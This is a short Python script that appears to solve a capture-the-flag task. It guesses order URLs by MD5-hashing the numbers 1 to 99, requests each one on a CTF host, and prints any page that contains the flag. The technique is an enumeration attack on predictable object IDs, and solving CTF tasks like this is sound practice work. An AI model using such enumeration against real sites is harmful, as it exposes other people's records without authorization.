import requests, hashlib
s = requests.session()
url = 'https://ea3aaccb-3c28-42b8-891d-093eee29ec7c.ctf.ctfinf.ru/orders/'
for x in range(1, 100):
    get = s.get(url + hashlib.md5(str(x).encode()).hexdigest()).text
    if 'vsosh' in get:
        print(get)
